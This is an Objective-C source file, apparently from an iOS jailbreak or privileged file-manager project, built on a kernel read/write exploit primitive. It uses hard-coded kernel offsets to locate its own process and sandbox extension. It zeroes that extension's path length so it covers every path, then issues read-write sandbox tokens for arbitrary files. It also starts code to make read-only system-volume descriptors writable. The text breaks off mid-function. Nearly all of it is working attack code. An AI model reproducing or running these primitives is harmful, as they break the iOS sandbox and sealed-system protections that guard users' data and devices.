// SPDX-License-Identifier: GPL-3.0-only
//
//  FacetKRWFile.m
//  VFS/sandbox primitives on top of the Terminus KRW engine.
//
//  Kernel field offsets and 24A446 (iPhone19,2 / iPhone19,7) data globals are
//  from the Terminus RemoteCall offset table. Sandbox-extension patch geometry
//  follows lara's SBX/VFS work (AGPL-3.0), rewritten against Terminus's pointer
//  canonicalization and read/write API.
//

#import "FacetKRWFile.h"
#import "FacetDynamicOffsets.h"
#import "krw.h"
#import "target_profile.h"

#include <errno.h>
#include <fcntl.h>
#include <limits.h>
#include <mach/mach.h>
#include <mach/vm_map.h>
#include <mach/vm_region.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/sysctl.h>
#include <unistd.h>
#import <dlfcn.h>
#import <objc/message.h>
#import <objc/runtime.h>

// Sandbox extension APIs used by the Terminus token path. These are the same
// private symbols Hotd0gShim.m uses for its external token flow.
extern char *sandbox_extension_issue_file(const char *extension_class,
                                          const char *path, uint32_t flags);
extern int64_t sandbox_extension_consume(const char *token);
extern int sandbox_extension_release(int64_t handle);

// Exact 24A446 layout from Terminus.
static const uint64_t kAllProcStatic = 0xfffffe000b7c8840ULL;
static const uint32_t kProcListNext = 0x0;
static const uint32_t kProcRO = 0x18;
static const uint32_t kProcROUcred = 0x30;
static const uint32_t kProcPID = 0x60;
static const uint32_t kProcTask = 0x768;
static const uint32_t kTaskMap = 0x28;

// lara SBX geometry. The proc/ucred fields above override its older offsets.
static const uint32_t kUcredCrLabel = 0x78;
static const uint32_t kLabelSandbox = 0x10;
static const uint32_t kSandboxExtSet = 0x10;

// iOS 27.0.1 sandbox extension set (xnu 13432). Layout verified from the
// Terminus sandbox-token path used by FilzaJailed27:
//   sandbox + 0x10              extension set
//   set + 8 * 0..8              class buckets (djb2(class) % 9)
//   class node + 0x00 next, + 0x08 extension list
//   extension + 0x00 next, + 0x36 type, + 0x40 path pointer, + 0x48 path length
static const uint32_t kExtNext = 0x00;
static const uint32_t kExtType = 0x36;
static const uint32_t kExtPath = 0x40;
static const uint32_t kExtPathLength = 0x48;
static const uint32_t kClassNodeNext = 0x00;
static const uint32_t kClassNodeExtensions = 0x08;
static const unsigned kSandboxClassBuckets = 9;
static const unsigned kSandboxSearchLimit = 4096;

// lara VFS geometry.
#define kPageSize 0x4000ULL
// iOS 27.0.1 (24A446) target layout verified from vm_map_protect,
// vm_map_region_recurse_64 and vm_map_entry_setup_symmetric_cow.
#define kVMMapHeader 0x00
#define kVMHeaderFirst 0x00
#define kVMHeaderNEntries 0x28
#define kVMHeaderPageShift 0x2c
#define kVMMapLock 0x30
#define kVMMapPmap 0x58
#define kVMEntryNext 0x08
#define kVMEntryStart 0x10
#define kVMEntryEnd 0x18
#define kVMEntryFlags 0x38
#define kVMProtShift 4
#define kVMProtMask 0x70ULL
#define kVMMaxProtShift 8
#define kVMMaxProtMask 0xF00ULL

// Terminus Duo pointer encoding. Classic 39-bit targets (including H17) are
// selected from the running kernel base rather than rejected by Duo-only
// heap range checks.
static const uint64_t kVAMask = 0x3ffffffffffULL;
static const uint64_t kVASign = 0x20000000000ULL;
static const uint64_t kTagMask = 0x0f00000000000000ULL;
static const uint64_t kClassicVAMask = 0x7fffffffffULL;
static const uint64_t kClassicVASign = 0x4000000000ULL;

static FacetKRWFileLogBlock gLogHandler;
static NSString *gLastError;
static BOOL gBulkOpen;
static BOOL gPrepared;
static BOOL gEscaped;
static uint64_t gOurProc;
static uint64_t gOurTask;
static uint64_t gTaskMapAddress;
static uint32_t gProcTaskOffset = kProcTask;
static uint64_t gCachedDynamicAllProc = 0;
static uint32_t gCachedDynamicProcTask = 0;
static NSLock *gDynamicCacheLock = nil;

static void FacetLog(NSString *format, ...) __attribute__((format(NSString, 1, 2)));
// Every step is also appended to a durable on-disk log: when the kernel
// panics, the console stream loses its last lines but this file survives.
static int gDurableLogFD = -1;

FOUNDATION_EXPORT void FacetKRWFileSetDurableLog(const char *path) {
    if (gDurableLogFD >= 0) { close(gDurableLogFD); gDurableLogFD = -1; }
    if (!path) return;
    int fd = open(path, O_WRONLY | O_CREAT | O_APPEND, 0644);
    gDurableLogFD = fd;
}

static void FacetLog(NSString *format, ...) {
    va_list args;
    va_start(args, format);
    NSString *message = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    if (gDurableLogFD >= 0) {
        NSData *line = [[message stringByAppendingString:@"\n"] dataUsingEncoding:NSUTF8StringEncoding];
        if (line) {
            write(gDurableLogFD, line.bytes, line.length);
            fsync(gDurableLogFD);
        }
    }
    if (gLogHandler) gLogHandler(message);
    NSLog(@"[FacetKRWFile] %@", message);
}

static void FacetSetError(NSString *format, ...) __attribute__((format(NSString, 1, 2)));
static void FacetSetError(NSString *format, ...) {
    va_list args;
    va_start(args, format);
    gLastError = [[NSString alloc] initWithFormat:format arguments:args];
    va_end(args);
    if (gLogHandler) gLogHandler([@"error: " stringByAppendingString:gLastError]);
    NSLog(@"[FacetKRWFile] error: %@", gLastError);
}

static BOOL FacetUsesClassicVA(void) {
    static int classic = -1;
    if (classic < 0) {
        uint64_t base = krw_info().kernelBase;
        classic = base &&
            (base & 0xffffff0000000000ULL) == 0xffffff0000000000ULL;
    }
    return classic == 1;
}

static uint64_t FacetVAMask(void) {
    return FacetUsesClassicVA() ? kClassicVAMask : kVAMask;
}

static uint64_t FacetVASign(void) {
    return FacetUsesClassicVA() ? kClassicVASign : kVASign;
}

static uint64_t FacetCanonicalize(uint64_t value) {
    uint64_t mask = FacetVAMask();
    uint64_t sign = FacetVASign();
    value &= mask;
    if (value & sign) value |= ~mask;
    return value;
}

static BOOL FacetIsKernelPointer(uint64_t value) {
    if (!value) return NO;
    uint64_t canonical = FacetCanonicalize(value);
    if (FacetUsesClassicVA()) {
        return (canonical & 0xffff000000000000ULL) == 0xffff000000000000ULL &&
            (canonical & kClassicVASign) != 0;
    }
    uint64_t normalized = canonical | kTagMask;
    return (normalized & 0xffff800000000000ULL) == 0xffff800000000000ULL &&
        (canonical & kVASign) != 0;
}

// Heap objects (task, proc, vm_map, ucred, label, sandbox) live in the kernel
// zone map. Requiring this range prevents a bogus pointer field from turning
// into a read of the kernel text/SPTM physical aperture.
static BOOL FacetIsHeapPointer(uint64_t value) {
    if (!FacetIsKernelPointer(value)) return NO;
    uint64_t canonical = FacetCanonicalize(value);
    if (FacetUsesClassicVA()) {
        // Match Terminus RemoteCall's moving 39-bit zone-map candidate range.
        // The proc/fd/vnode/sandbox chain checks below remain authoritative.
        uint64_t top = canonical >> 32;
        return top >= 0xffffffc0ULL && top <= 0xfffffff0ULL;
    }
    uint64_t normalized = canonical | kTagMask;
    return normalized >= 0xfffffe1000000000ULL &&
        normalized < 0xfffffe4000000000ULL;
}

static uint64_t FacetPointerForAccess(uint64_t raw) {
    uint64_t canonical = FacetCanonicalize(raw);
    uint64_t simple = (canonical & ~kTagMask) | (raw & kTagMask);
    if (FacetIsKernelPointer(simple)) return simple;

    // SPTM may store a pointer with an SMR-style transform instead of a plain
    // PAC-tagged pointer. This mirrors Terminus's RCDecodeSMRPointer.
    uint64_t mask = FacetVAMask();
    uint64_t sign = FacetVASign();
    uint64_t value = raw & mask;
    if ((value & sign) == 0) {
        if (!value) return simple;
        value = (value & ~0x3fffULL & ~sign) | sign;
    } else {
        value &= ~0x1fULL;
    }
    uint64_t smrCanonical = FacetCanonicalize(value);
    uint64_t smr = (smrCanonical & ~kTagMask) | (raw & kTagMask);
    return FacetIsKernelPointer(smr) ? smr : simple;
}

static BOOL FacetKRead(uint64_t address, void *buffer, size_t size) {
    int status = krw_kreadbuf(address, buffer, size);
    if (status != 0) {
        FacetSetError(@"kernel read 0x%llx size %zu failed (%d): %@",
                      (unsigned long long)address, size, status, krw_last_error());
        return NO;
    }
    return YES;
}

static BOOL FacetKWrite(uint64_t address, const void *buffer, size_t size) {
    int status = krw_kwritebuf(address, buffer, size);
    if (status != 0) {
        FacetSetError(@"kernel write 0x%llx size %zu failed (%d): %@",
                      (unsigned long long)address, size, status, krw_last_error());
        return NO;
    }
    return YES;
}

static BOOL FacetRead64Raw(uint64_t address, uint64_t *out) {
    uint64_t value = 0;
    if (!FacetKRead(address, &value, sizeof(value))) return NO;
    *out = value;
    return YES;
}

static BOOL FacetRead32(uint64_t address, uint32_t *out) {
    uint32_t value = 0;
    if (!FacetKRead(address, &value, sizeof(value))) return NO;
    *out = value;
    return YES;
}

static BOOL FacetReadPointer(uint64_t address, uint64_t *out) {
    uint64_t raw = 0;
    if (!FacetRead64Raw(address, &raw)) return NO;
    uint64_t pointer = FacetPointerForAccess(raw);
    if (!FacetIsHeapPointer(pointer)) {
        FacetSetError(@"pointer at 0x%llx is outside the kernel heap: raw=0x%llx",
                      (unsigned long long)address, (unsigned long long)raw);
        return NO;
    }
    *out = pointer;
    return YES;
}

static NSString *FacetSysctlString(const char *name) {
    size_t size = 0;
    if (sysctlbyname(name, NULL, &size, NULL, 0) != 0 || size < 2) return @"";
    char *buffer = calloc(1, size);
    if (!buffer) return @"";
    NSString *value = @"";
    if (sysctlbyname(name, buffer, &size, NULL, 0) == 0) {
        value = [NSString stringWithUTF8String:buffer] ?: @"";
    }
    free(buffer);
    return value;
}

static BOOL FacetCurrentTargetIsSupported(void) {
    NSString *machine = FacetSysctlString("hw.machine");
    NSString *build = FacetSysctlString("kern.osversion");
    const KRWTargetProfile *profile = KRWTargetProfileFind(machine, build);
    if (!profile) {
        FacetSetError(@"unsupported target %@/%@ (no dynamic or validated profile)", machine, build);
        return NO;
    }
    return YES;
}

static BOOL FacetUsesSocketCarrier(void) {
    const KRWTargetProfile *profile = KRWTargetProfileFind(
        FacetSysctlString("hw.machine"), FacetSysctlString("kern.osversion"));
    if (!profile) return NO;
    return !strcmp(profile->identifier, "ipad16,1-24B156") ||
        !strcmp(profile->identifier, "iphone12,8-24B156");
}

static int FacetKMax64(uint64_t address, uint64_t value) {
    // Socket targets have no ANE max carrier after ANE stops. The values used
    // by the file layer are complete qword replacements, so exact store is
    // equivalent there and includes its own readback.
    return FacetUsesSocketCarrier()
        ? krw_kwrite64_exact(address, value)
        : krw_kmax64(address, value);
}

static uint64_t FacetCachedDynamicAllProc(void) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{ gDynamicCacheLock = [NSLock new]; });
    [gDynamicCacheLock lock];
    uint64_t value = gCachedDynamicAllProc;
    [gDynamicCacheLock unlock];
    return value;
}

static uint64_t FacetAllProcAddress(void) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{ gDynamicCacheLock = [NSLock new]; });
    [gDynamicCacheLock lock];
    if (gCachedDynamicAllProc) {
        uint64_t cached = gCachedDynamicAllProc;
        [gDynamicCacheLock unlock];
        return cached;
    }
    [gDynamicCacheLock unlock];
    // Resolve from the exact cache downloaded by Terminus. The current target
    // retains its old fallback; every other target must prove its own dynamic
    // address and proc-layout fingerprint instead of borrowing 24A446.
    NSString *machine = FacetSysctlString("hw.machine");
    NSString *build = FacetSysctlString("kern.osversion");
    const KRWTargetProfile *profile = KRWTargetProfileFind(machine, build);
    if (profile && profile->allproc && profile->allproc >= 0xfffffe0000000000ULL) {
        [gDynamicCacheLock lock];
        gCachedDynamicAllProc = profile->allproc;
        gCachedDynamicProcTask = profile->procTaskOffset;
        if (profile->procTaskOffset >= 0x100) gProcTaskOffset = profile->procTaskOffset;
        [gDynamicCacheLock unlock];
        FacetLog(@"allproc source=dynamic-profile value=0x%llx", profile->allproc);
        return profile->allproc;
    }
    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    NSString *caches = NSSearchPathForDirectoriesInDomains(NSCachesDirectory, NSUserDomainMask, YES).firstObject;
    NSString *cacheName = profile ? [NSString stringWithFormat:@"kernelcache.%s.im4p", profile->identifier] : nil;
    NSString *cachedPath = cacheName ? [caches stringByAppendingPathComponent:[@"Kernelcaches" stringByAppendingPathComponent:cacheName]] : nil;
    NSString *documentPath = [docs stringByAppendingPathComponent:@"kernelcache"];
    NSMutableArray<NSString *> *paths = [NSMutableArray array];
    if (cachedPath) [paths addObject:cachedPath];
    [paths addObject:documentPath];
    for (NSString *path in paths) {
        if (![[NSFileManager defaultManager] fileExistsAtPath:path]) continue;
        NSError *error = nil;
        NSDictionary *result = FacetXPFEvaluateKernelcache(path, &error);
        uint64_t allproc = [result[@"allproc"] unsignedLongLongValue];
        uint64_t procSize = [result[@"procStructSize"] unsignedLongLongValue];
        if (allproc && procSize >= 0x100 && procSize <= 0x2000 && !(procSize & 7)) {
            [gDynamicCacheLock lock];
            gCachedDynamicAllProc = allproc;
            gCachedDynamicProcTask = (uint32_t)procSize;
            gProcTaskOffset = (uint32_t)procSize;
            [gDynamicCacheLock unlock];
            FacetLog(@"allproc source=XPF value=0x%llx proc/task offset=0x%llx path=%@",
                     allproc, procSize, path);
            return allproc;
        }
        FacetLog(@"allproc XPF unavailable: %@ procSize=0x%llx path=%@",
                 error.localizedDescription ?: result[@"dictionaryError"] ?: @"missing item",
                 procSize, path);
    }
    BOOL fallbackAllowed = [build isEqualToString:@"24A446"] &&
        ([machine isEqualToString:@"iPhone19,7"] || [machine isEqualToString:@"iPhone19,2"]);
    if (fallbackAllowed) {
        [gDynamicCacheLock lock];
        gCachedDynamicAllProc = kAllProcStatic;
        gCachedDynamicProcTask = kProcTask;
        gProcTaskOffset = kProcTask;
        [gDynamicCacheLock unlock];
        FacetLog(@"allproc source=fallback value=0x%llx", kAllProcStatic);
        return kAllProcStatic;
    }
    FacetSetError(@"dynamic allproc/proc layout unavailable for %@/%@", machine, build);
    return 0;
}
static BOOL FacetFindSelfProc(void) {
    KRWInfo info = krw_info();
    uint64_t raw = 0;
    uint64_t allproc = FacetAllProcAddress();
    if (!allproc) return NO;
    if (!FacetRead64Raw(allproc + info.kernelSlide, &raw)) return NO;
    uint64_t proc = FacetPointerForAccess(raw);
    pid_t selfPID = getpid();
    for (unsigned index = 0; index < 4096 && FacetIsHeapPointer(proc); index++) {
        uint32_t pid = 0;
        if (!FacetRead32(proc + kProcPID, &pid)) return NO;
        if ((pid_t)pid == selfPID) {
            gOurProc = proc;
            gOurTask = proc + gProcTaskOffset;
            return YES;
        }
        if (!FacetRead64Raw(proc + kProcListNext, &raw)) return NO;
        if (!raw) break;
        proc = FacetPointerForAccess(raw);
    }
    FacetSetError(@"PID %d not found in allproc", selfPID);
    return NO;
}

static BOOL FacetTryRead64(uint64_t address, uint64_t *out);

static void FacetValidateTaskChain(void) {
    uint64_t firstThread = 0, tro = 0, owner = 0, troTask = 0;
    uint64_t troProcRaw = 0;
    if (!FacetReadPointer(gOurTask + 0x50, &firstThread)) {
        FacetLog(@"task validation: first thread unavailable");
        return;
    }
    // Cyanide's exact iPhone18,x/24A446 table places thread_t_ro at 0x420;
    // retain the Duo 0x428 diagnostic layout for other targets.
    NSString *machine = FacetSysctlString("hw.machine");
    NSString *build = FacetSysctlString("kern.osversion");
    uint32_t threadROOffset = [machine hasPrefix:@"iPhone18,"] &&
        [build isEqualToString:@"24A446"] ? 0x420 : 0x428;
    if (!FacetReadPointer(firstThread + threadROOffset, &tro)) {
        FacetLog(@"task validation: thread_ro unavailable");
        return;
    }
    BOOL haveOwner = FacetReadPointer(tro + 0x00, &owner);
    BOOL haveTask = FacetReadPointer(tro + 0x28, &troTask);
    BOOL haveProcRaw = FacetRead64Raw(tro + 0x18, &troProcRaw);
    uint64_t troProc = FacetPointerForAccess(troProcRaw);
    FacetLog(@"task validation: task=0x%llx thread=0x%llx tro=0x%llx ownerMatch=%d taskMatch=%d procMatch=%d troTask=0x%llx troProc=0x%llx",
             (unsigned long long)gOurTask, (unsigned long long)firstThread,
             (unsigned long long)tro,
             haveOwner && owner == firstThread,
             haveTask && troTask == gOurTask,
             haveProcRaw && troProc == gOurProc,
             (unsigned long long)(haveTask ? troTask : 0),
             (unsigned long long)(haveProcRaw ? troProc : 0));
}

static BOOL FacetTryRead64(uint64_t address, uint64_t *out) {
    uint64_t value = 0;
    if (krw_kreadbuf(address, &value, sizeof(value)) != 0) return NO;
    *out = value;
    return YES;
}

// Decode a kernel data pointer carrying a PAC signature/MTE tag. This mirrors
// Terminus's pointer handling: the tag bits must be preserved for the kernel
// copy the read crosses.
static uint64_t FacetSandboxDecodePointer(uint64_t raw) {
    if (!raw) return 0;
    uint64_t decoded = FacetPointerForAccess(raw);
    if (FacetIsKernelPointer(decoded)) return decoded;
    if (FacetUsesClassicVA()) {
        uint64_t forced = FacetCanonicalize(raw | 0xffffff8000000000ULL);
        return FacetIsKernelPointer(forced) ? forced : 0;
    }
    uint64_t forced = raw | 0xf0ff800000000000ULL;
    if (FacetIsKernelPointer(forced)) return forced;
    return 0;
}

static BOOL FacetSandboxReadPointer(uint64_t address, uint64_t *out) {
    uint64_t raw = 0;
    if (!FacetRead64Raw(address, &raw)) return NO;
    uint64_t pointer = FacetSandboxDecodePointer(raw);
    if (!pointer) return NO;
    *out = pointer;
    return YES;
}

static BOOL FacetSandboxReadPath(uint64_t extension, const char *wantedPath,
                                 size_t wantedLength) {
    uint8_t type = 0xff;
    uint64_t pathRaw = 0, length = 0;
    if (!FacetRead64Raw(extension + kExtPath, &pathRaw) ||
        !FacetRead64Raw(extension + kExtPathLength, &length)) {
        return NO;
    }
    if (wantedLength >= PATH_MAX || length != wantedLength) return NO;
    if (!FacetKRead(extension + kExtType, &type, sizeof(type))) return NO;
    if (type != 0) return NO; // only file extensions (not directories)
    uint64_t path = FacetSandboxDecodePointer(pathRaw);
    if (!path) return NO;
    char stored[PATH_MAX] = {0};
    if (!FacetKRead(path, stored, wantedLength)) return NO;
    return memcmp(stored, wantedPath, wantedLength) == 0;
}

// Terminus's zero carrier is a kernel gadget whose loadModelData returns
// before the mapped store lands (Terminus itself waits 1200 ms after the
// composed exact write). Issuing the next KRW model inside that window
// overwrites the fake context the gadget restores x29 from, and the store
// lands on a stale pointer. Always settle before touching KRW again.
static const useconds_t kKRWWriteSettleMicros = 1500000;

static int FacetKZero64Settled(uint64_t address) {
    int status = krw_kzero64(address);
    if (status != KRWStatusOK) return status;
    usleep(kKRWWriteSettleMicros);
    return KRWStatusOK;
}

// Find the consumed extension for our own container inside the process's
// sandbox extension set. Returns the extension object and the proc_ro offset
// that produced the ucred chain.
static BOOL FacetFindOwnSandboxExtension(const char *ownPath,
                                         uint64_t *extensionOut,
                                         uint32_t *ucredOffsetOut) {
    uint64_t procRO = 0;
    if (!FacetReadPointer(gOurProc + kProcRO, &procRO)) return NO;

    // The Terminus table records p_ucred at +0x30 for 24A446. The remaining
    // candidates are fallbacks for nearby builds and are only treated as a
    // ucred when the full label -> sandbox -> extension-set chain validates.
    static const uint32_t kCredOffsets[] = {
        0x30, 0x28, 0x20, 0x18, 0x10, 0x38, 0x40
    };
    const size_t wanted = strlen(ownPath);

    for (unsigned i = 0; i < sizeof(kCredOffsets) / sizeof(*kCredOffsets); i++) {
        uint32_t off = kCredOffsets[i];
        uint64_t raws[5] = {0, 0, 0, 0, 0};
        if (!FacetRead64Raw(procRO + off, &raws[0])) continue;
        uint64_t ucred = FacetSandboxDecodePointer(raws[0]);
        if (!ucred || !FacetIsKernelPointer(ucred)) continue;
        if (!FacetRead64Raw(ucred + kUcredCrLabel, &raws[1])) continue;
        uint64_t label = FacetSandboxDecodePointer(raws[1]);
        if (!label) continue;
        if (!FacetRead64Raw(label + kLabelSandbox, &raws[2])) continue;
        uint64_t sandbox = FacetSandboxDecodePointer(raws[2]);
        if (!sandbox) continue;
        if (!FacetRead64Raw(sandbox + kSandboxExtSet, &raws[3])) continue;
        uint64_t set = FacetSandboxDecodePointer(raws[3]);
        if (!set) continue;

        for (unsigned bucket = 0; bucket < kSandboxClassBuckets; bucket++) {
            uint64_t node = 0;
            if (!FacetSandboxReadPointer(set + bucket * 8, &node)) continue;
            for (unsigned n = 0; node && n < kSandboxSearchLimit; n++) {
                uint64_t extension = 0;
                if (FacetSandboxReadPointer(node + kClassNodeExtensions,
                                            &extension)) {
                    for (unsigned e = 0; extension && e < kSandboxSearchLimit; e++) {
                        if (FacetSandboxReadPath(extension, ownPath, wanted)) {
                                                    *extensionOut = extension;
                            if (ucredOffsetOut) *ucredOffsetOut = off;
                            FacetLog(@"sandbox own extension 0x%llx bucket=%u ucred=0x%llx proc_ro+0x%x",
                                     (unsigned long long)extension, bucket,
                                     (unsigned long long)ucred, off);
                            return YES;
                        }
                        uint64_t next = 0;
                        if (!FacetSandboxReadPointer(extension + kExtNext, &next)) break;
                        extension = next;
                    }
                }
                uint64_t nextNode = 0;
                if (!FacetSandboxReadPointer(node + kClassNodeNext, &nextNode)) break;
                node = nextNode;
            }
        }
    }
    return NO;
}

FOUNDATION_EXPORT NSDictionary<NSString *, NSString *> *
FacetKRWIssueSandboxTokens(NSArray<NSString *> *paths,
                           NSString * _Nullable * _Nullable failure) {
    @autoreleasepool {
        NSMutableDictionary<NSString *, NSString *> *tokens =
            [NSMutableDictionary dictionary];
        int64_t ownHandle = -1;
        NSString *error = nil;

        @try {
            if (paths.count == 0) {
                error = @"no sandbox paths requested";
                if (failure) *failure = error;
                return nil;
            }
            if (FacetKRWFilePrepare() != 0) {
                error = FacetKRWFileLastError();
                if (failure) *failure = error;
                return nil;
            }

            // An ordinary extension for a directory this process already owns.
            NSString *temporary = [NSTemporaryDirectory()
                stringByStandardizingPath];
            char resolved[PATH_MAX] = {0};
            const char *temporaryPath = temporary.fileSystemRepresentation;
            if (!realpath(temporaryPath, resolved)) {
                error = [NSString stringWithFormat:
                    @"realpath(%@) failed: %s", temporary, strerror(errno)];
                if (failure) *failure = error;
                return nil;
            }
            size_t ownLength = strlen(resolved);
            while (ownLength > 1 && resolved[ownLength - 1] == '/') {
                resolved[--ownLength] = 0;
            }
            char *ownToken = sandbox_extension_issue_file(
                "com.apple.app-sandbox.read-write", resolved, 0);
            if (!ownToken) {
                error = [NSString stringWithFormat:
                    @"sandbox_extension_issue_file(%s) failed: %s",
                    resolved, strerror(errno)];
                if (failure) *failure = error;
                return nil;
            }
            ownHandle = sandbox_extension_consume(ownToken);
            free(ownToken);
            if (ownHandle < 0) {
                error = [NSString stringWithFormat:
                    @"sandbox_extension_consume failed: %s", strerror(errno)];
                if (failure) *failure = error;
                return nil;
            }

            FacetLog(@"locating own extension for %s", resolved);
            uint64_t extension = 0;
            uint32_t ucredOffset = 0;
            if (!FacetFindOwnSandboxExtension(resolved, &extension,
                                              &ucredOffset)) {
                error = [NSString stringWithFormat:
                    @"own sandbox extension for %s not found in the extension set",
                    resolved];
                if (failure) *failure = error;
                return nil;
            }

            // Clearing the path length makes this extension a prefix of every
            // path. Use the zero carrier only; no non-zero heap write is made.
            FacetLog(@"clearing own extension path length at 0x%llx",
                     (unsigned long long)(extension + kExtPathLength));
            int zeroStatus = FacetKZero64Settled(extension + kExtPathLength);
            if (zeroStatus != KRWStatusOK) {
                error = [NSString stringWithFormat:
                    @"extension length clear failed: %@", krw_last_error()];
                if (failure) *failure = error;
                return nil;
            }
            FacetLog(@"zero settled; reading back path length");
            uint64_t lengthAfter = ~0ULL;
            if (!FacetRead64Raw(extension + kExtPathLength, &lengthAfter) ||
                lengthAfter != 0) {
                error = [NSString stringWithFormat:
                    @"extension length readback 0x%llx", (unsigned long long)lengthAfter];
                if (failure) *failure = error;
                return nil;
            }

            for (NSString *path in paths) {
                const char *filePath = path.fileSystemRepresentation;
                if (!filePath || filePath[0] != '/') continue;
                errno = 0;
                char *issued = sandbox_extension_issue_file(
                    "com.apple.app-sandbox.read-write", filePath, 0);
                if (!issued) {
                    FacetLog(@"token for %@ refused (errno %d: %s)", path,
                             errno, strerror(errno));
                    if (!error) {
                        error = [NSString stringWithFormat:
                            @"token for %@ refused: %s", path, strerror(errno)];
                    }
                    continue;
                }
                tokens[path] = [NSString stringWithUTF8String:issued];
                free(issued);
                FacetLog(@"sandbox token issued for %@", path);
            }

            if (tokens.count == 0) {
                if (!error) error = @"no sandbox tokens were issued";
                if (failure) *failure = error;
                return nil;
            }
            if (failure) *failure = error;
            gEscaped = YES;
            gLastError = @"";
            FacetLog(@"issued %lu sandbox token(s) using proc_ro+0x%x",
                     (unsigned long)tokens.count, ucredOffset);
            return tokens;
        } @finally {
            if (ownHandle >= 0) {
                FacetKRWFileParkCarrier();
                int released = sandbox_extension_release(ownHandle);
                FacetLog(@"own sandbox extension released=%d", released == 0);
            }
        }
    }
}

// The ANE carrier keeps dereferencing its last target from kernel context
// after our call returns. If that object is freed later (a closed descriptor's
// fileglob, a released sandbox extension) the next ANE user in any process
// faults on the stale pointer. Re-point the carrier at the static all_proc
// list head, which lives forever, before anything we touched can be freed.
FOUNDATION_EXPORT void FacetKRWFileParkCarrier(void) {
    KRWInfo info = krw_info();
    if (info.kernelSlide == 0) return;
    uint64_t allproc = FacetCachedDynamicAllProc();
    if (!allproc) {
        FacetLog(@"carrier park skipped: dynamic allproc not resolved yet");
        return;
    }
    uint64_t sink = 0;
    for (unsigned i = 0; i < 2; i++) {
        if (krw_kreadbuf(allproc + info.kernelSlide, &sink, sizeof(sink)) != KRWStatusOK) break;
    }
    FacetLog(@"carrier parked on all_proc");
}

FOUNDATION_EXPORT void FacetKRWFileSetLogHandler(FacetKRWFileLogBlock handler) {
    gLogHandler = [handler copy];
}

static BOOL FacetResolveFileglob(int fd, uint64_t *fileglobOut, uint64_t *headerOut);
static BOOL FacetResolveVnode(uint64_t fileglob, uint64_t *vnodeOut);
static BOOL FacetResolveMount(uint64_t vnode, uint64_t *mountOut, uint32_t *flagOffsetOut);
static BOOL FacetValidateFileLayout(void);

FOUNDATION_EXPORT int FacetKRWFilePrepare(void) {
    @autoreleasepool {
        if (gPrepared) return 0;
        if (!krw_is_ready()) {
            FacetSetError(@"Terminus KRW is not initialized");
            return -1;
        }
        if (!FacetCurrentTargetIsSupported()) return -2;
        if (!gBulkOpen) {
            int status = krw_kread_bulk_session_begin();
            if (status == KRWStatusOK) {
                gBulkOpen = YES;
            } else if (status == KRWStatusInvalidArgument && FacetUsesSocketCarrier()) {
                // Stable socket targets have no bulk session.
                gBulkOpen = NO;
            } else {
                FacetSetError(@"bulk-read session begin failed (%d): %@",
                              status, krw_last_error());
                return -3;
            }
        }
        if (!FacetFindSelfProc() || !FacetIsHeapPointer(gOurTask)) {
            FacetSetError(@"current proc/task pointer is outside the kernel heap");
            FacetKRWFileEnd();
            return -4;
        }
        FacetValidateTaskChain();
        if (!FacetValidateFileLayout()) {
            FacetKRWFileEnd();
            return -5;
        }
        gTaskMapAddress = 0;
        gPrepared = YES;
        FacetLog(@"prepared pid=%d proc=0x%llx task=0x%llx",
                 getpid(), (unsigned long long)gOurProc,
                 (unsigned long long)gOurTask);
        return 0;
    }
}

// Resolve fd -> fileproc -> fileglob for this process (iOS 27 layout,
// cross-checked against fcntl in the 24A446 kernel: proc+0xf8 is the
// PAC-signed fd array, fileproc+0x10 the PAC-signed fileglob, fg_flag and
// fg_type live at +0x10/+0x14, fg_data at +0x38).
// The read carrier dereferences the qword 0x28 past every address it reads,
// i.e. array[fd+5], so fd..fd+5 must all be open.
static BOOL FacetResolveFileglob(int fd, uint64_t *fileglobOut, uint64_t *headerOut) {
    uint64_t raw = 0, array = 0, fileproc = 0, fileglob = 0, header = 0;
    FacetLog(@"fg: reading fd array pointer (proc+0xf8)");
    if (!FacetRead64Raw(gOurProc + 0xf8, &raw) ||
        !FacetIsHeapPointer(array = FacetPointerForAccess(raw))) {
        FacetSetError(@"proc+0xf8 is not a heap pointer (0x%llx)", (unsigned long long)raw);
        return NO;
    }
    FacetLog(@"fg: fd array=0x%llx, reading slot %d", (unsigned long long)array, fd);
    if (!FacetSandboxReadPointer(array + (uint64_t)fd * 8, &fileproc) ||
        !FacetIsHeapPointer(fileproc)) {
        FacetSetError(@"fd %d has no live fileproc", fd);
        return NO;
    }
    FacetLog(@"fg: fileproc=0x%llx, reading fileglob", (unsigned long long)fileproc);
    if (!FacetRead64Raw(fileproc + 0x10, &raw) ||
        !FacetIsHeapPointer(fileglob = FacetPointerForAccess(raw))) {
        FacetSetError(@"fileproc 0x%llx has no fileglob", (unsigned long long)fileproc);
        return NO;
    }
    FacetLog(@"fg: fileglob=0x%llx, reading fg_flag/fg_type", (unsigned long long)fileglob);
    if (!FacetRead64Raw(fileglob + 0x10, &header) ||
        (uint32_t)(header >> 32) != 1 /* DTYPE_VNODE */) {
        FacetSetError(@"fileglob 0x%llx header 0x%llx is not a vnode",
                      (unsigned long long)fileglob, (unsigned long long)header);
        return NO;
    }
    FacetLog(@"fd %d: fileproc=0x%llx fileglob=0x%llx fg_flag=0x%x fg_type=%u",
             fd, (unsigned long long)fileproc, (unsigned long long)fileglob,
             (uint32_t)header, (uint32_t)(header >> 32));
    *fileglobOut = fileglob;
    *headerOut = header;
    return YES;
}

// System-volume (sealed, read-only) files: Filza's recipe for 24A446.
// v_writecount is vnode+0xb0 (vnode_rele_ext's panic argument) and v_mount is
// vnode+0xd8 (fstatfs); mnt_flag is located by its MNT_RDONLY|MNT_ROOTFS bits.
static const uint32_t kVnodeVWritecount = 0xb0;
static const uint32_t kVnodeVMount = 0xd8;
static const uint32_t kFileglobFgData = 0x38;
static const uint64_t kMntRdOnlyRootFs = 0x0000000000004001ULL;

static BOOL FacetResolveVnode(uint64_t fileglob, uint64_t *vnodeOut);

// Grant FWRITE to an already-open read-only descriptor. Permission (DAC) is
// only checked at open; write(2) consults fg_flag. Only the max carrier is
// used, which sets bits and never needs the zero carrier.
FOUNDATION_EXPORT int FacetKRWFileMakeDescriptorWritable(int fd) {
    @autoreleasepool {
        if (!gEscaped) {
